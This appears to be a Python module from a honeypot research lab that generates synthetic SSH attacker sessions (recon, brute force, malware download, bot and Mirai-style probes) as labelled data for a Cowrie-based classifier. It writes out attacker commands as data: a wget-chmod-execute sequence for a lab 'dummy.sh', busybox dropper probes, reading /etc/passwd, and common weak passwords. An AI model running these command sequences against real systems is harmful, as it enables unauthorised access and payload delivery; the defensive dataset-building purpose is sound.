"""Transport-independent attack scenarios (pure data, no I/O).

A scenario turns an RNG into a ``SessionPlan``: the login attempts and the shell
actions (with think-time) one lab attacker performs. The same plan can be rendered
as Cowrie JSONL (dry-run) or replayed over real SSH by a transport.
"""

from __future__ import annotations

import random
from dataclasses import dataclass, field
from typing import Callable

from src.common.taxonomy import label_to_id

DUMMY_PAYLOAD_URL = "http://192.168.56.1:8000/dummy.sh"  # lab-internal inert file, never real malware


@dataclass(frozen=True)
class LoginAttempt:
    username: str
    password: str
    success: bool
    delay: float  # seconds since previous step


@dataclass(frozen=True)
class ShellStep:
    command: str
    delay: float  # think-time before typing the command
    failed: bool = False
    download_url: str | None = None  # emits a file_download event after the command
    download_sha: str | None = None


@dataclass
class SessionPlan:
    scenario: str
    label: str
    logins: list[LoginAttempt] = field(default_factory=list)
    steps: list[ShellStep] = field(default_factory=list)

    @property
    def label_id(self) -> int:
        return label_to_id(self.label)


_USERS = ["root", "admin", "ubuntu", "pi", "user", "test"]
# Passwords that must be ACCEPTED by the lab honeypot (avoid Cowrie's default-denied root/root, root/123456).
_PASSWORDS = ["password", "admin", "toor", "1234", "letmein", "qwerty", "changeme", "welcome1"]
# Brute-force passwords carry this marker; sandbox/cowrie_static/userdb.txt denies them so the
# login really fails in a real Cowrie run (otherwise Cowrie's default userdb would accept them).
BRUTE_FORCE_PW_PREFIX = "bf-"


def _hex(rng: random.Random, n: int = 64) -> str:
    return "".join(rng.choice("0123456789abcdef") for _ in range(n))


def recon_scan(rng: random.Random) -> SessionPlan:
    """Quick banner/port check: login then at most 2 fast commands."""
    plan = SessionPlan("recon_scan", "recon_scan")
    plan.logins.append(LoginAttempt("root", rng.choice(_PASSWORDS), True, round(rng.uniform(0.2, 1.0), 3)))
    for cmd in rng.sample(["uname -a", "cat /proc/cpuinfo", "uname -m", "whoami"], k=rng.randint(1, 2)):
        plan.steps.append(ShellStep(cmd, round(rng.uniform(0.1, 0.6), 3)))
    return plan


def brute_force(rng: random.Random) -> SessionPlan:
    """Credential stuffing: >=3 failed logins, never gets a shell."""
    plan = SessionPlan("brute_force", "brute_force")
    user = rng.choice(_USERS)  # one username per connection (hydra -l user -P list), many passwords
    for _ in range(rng.randint(4, 9)):
        plan.logins.append(
            LoginAttempt(user, BRUTE_FORCE_PW_PREFIX + rng.choice(_PASSWORDS) + str(rng.randint(0, 99)), False,
                         round(rng.uniform(0.3, 1.2), 3))
        )
    return plan


def malware_download(rng: random.Random) -> SessionPlan:
    """Fetches and runs an inert dummy payload from the lab's own host."""
    plan = SessionPlan("malware_download", "malware_delivery")
    plan.logins.append(LoginAttempt("root", rng.choice(_PASSWORDS), True, round(rng.uniform(0.3, 1.0), 3)))
    plan.steps += [
        ShellStep("cd /tmp", round(rng.uniform(0.2, 0.8), 3)),
        ShellStep(f"wget {DUMMY_PAYLOAD_URL}", round(rng.uniform(0.2, 0.8), 3),
                  download_url=DUMMY_PAYLOAD_URL, download_sha=_hex(rng)),
        ShellStep("chmod +x dummy.sh", round(rng.uniform(0.2, 0.8), 3)),
        ShellStep("./dummy.sh", round(rng.uniform(0.2, 0.8), 3)),
    ]
    return plan


def bot_script(rng: random.Random) -> SessionPlan:
    """Scripted post-login commands at near-constant cadence, no download."""
    plan = SessionPlan("bot_script", "automated_bot")
    plan.logins.append(LoginAttempt("root", rng.choice(_PASSWORDS), True, round(rng.uniform(0.2, 0.6), 3)))
    cmds = ["uname -a", "cat /proc/cpuinfo", "free -m", "ls -la /", "ps aux", "crontab -l"]
    cadence = rng.uniform(0.1, 0.35)
    for cmd in cmds[: rng.randint(4, len(cmds))]:
        plan.steps.append(ShellStep(cmd, round(cadence + rng.uniform(0.0, 0.05), 3)))
    return plan


def human_typing(rng: random.Random) -> SessionPlan:
    """Manual exploration: irregular pauses, navigation commands, an occasional typo."""
    plan = SessionPlan("human_typing", "human_interactive")
    plan.logins.append(LoginAttempt("admin", rng.choice(_PASSWORDS), True, round(rng.uniform(1.5, 4.0), 3)))
    pool = ["ls -la", "cd /etc", "cat /etc/passwd", "pwd", "whoami", "cd /var/log", "ls", "ps aux", "history"]
    cmds = rng.sample(pool, k=rng.randint(5, 8))
    if rng.random() < 0.7:
        cmds.insert(rng.randint(1, len(cmds) - 1), "ls -lz")  # typo -> command failed
    for cmd in cmds:
        plan.steps.append(ShellStep(cmd, round(rng.uniform(0.8, 9.5), 3), failed=(cmd == "ls -lz")))
    plan.steps.append(ShellStep("exit", round(rng.uniform(0.8, 3.0), 3)))
    return plan


def mirai_bot(rng: random.Random) -> SessionPlan:
    """Mirai-style telnet/SSH dropper probe replayed as plain commands: IoT shell escape words, busybox
    capability checks and a bare ``tftp; wget`` (no URL, nothing is downloaded), at machine speed.

    Labelled ``automated_bot`` (not ``malware_delivery``): no payload is fetched, see docs/labeling_guide.md.
    Only two public families are modelled; others seen in real logs are deliberately NOT generated so
    the Kaggle test sample still contains unseen bot families.
    """
    plan = SessionPlan("mirai_bot", "automated_bot")
    plan.logins.append(LoginAttempt("root", rng.choice(_PASSWORDS), True, round(rng.uniform(0.2, 0.6), 3)))
    tok = "".join(rng.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZ") for _ in range(5))
    if rng.random() < 0.6:
        cmds = ["enable", "system", "shell", "sh", "cat /proc/mounts", f"/bin/busybox {tok}", "cd /dev/shm",
                "cat .s || cp /bin/echo .s", f"/bin/busybox {tok}", "tftp; wget", f"/bin/busybox {tok}",
                "dd bs=52 count=1 if=.s || cat .s || while read i; do echo $i; done < .s", f"/bin/busybox {tok}",
                "rm .s; exit"]
    else:
        cmds = ["enable", "system", "shell", "sh", "ping; sh",
                rng.choice(["/bin/busybox cat /proc/self/exe || cat /proc/self/exe",
                            "busybox dd if=$SHELL bs=22 count=1||dd if=/proc/self/exe bs=22 count=1"])]
    cadence = rng.uniform(0.05, 0.25)
    for cmd in cmds:
        plan.steps.append(ShellStep(cmd, round(cadence + rng.uniform(0.0, 0.04), 3)))
    return plan


SCENARIOS: dict[str, Callable[[random.Random], SessionPlan]] = {
    "recon_scan": recon_scan,
    "brute_force": brute_force,
    "malware_download": malware_download,
    "bot_script": bot_script,
    "human_typing": human_typing,
    "mirai_bot": mirai_bot,
}
# Scenarios run by default; extras are opt-in (--scenarios) so seeded runs stay reproducible.
DEFAULT_SCENARIOS = ("recon_scan", "brute_force", "malware_download", "bot_script", "human_typing")
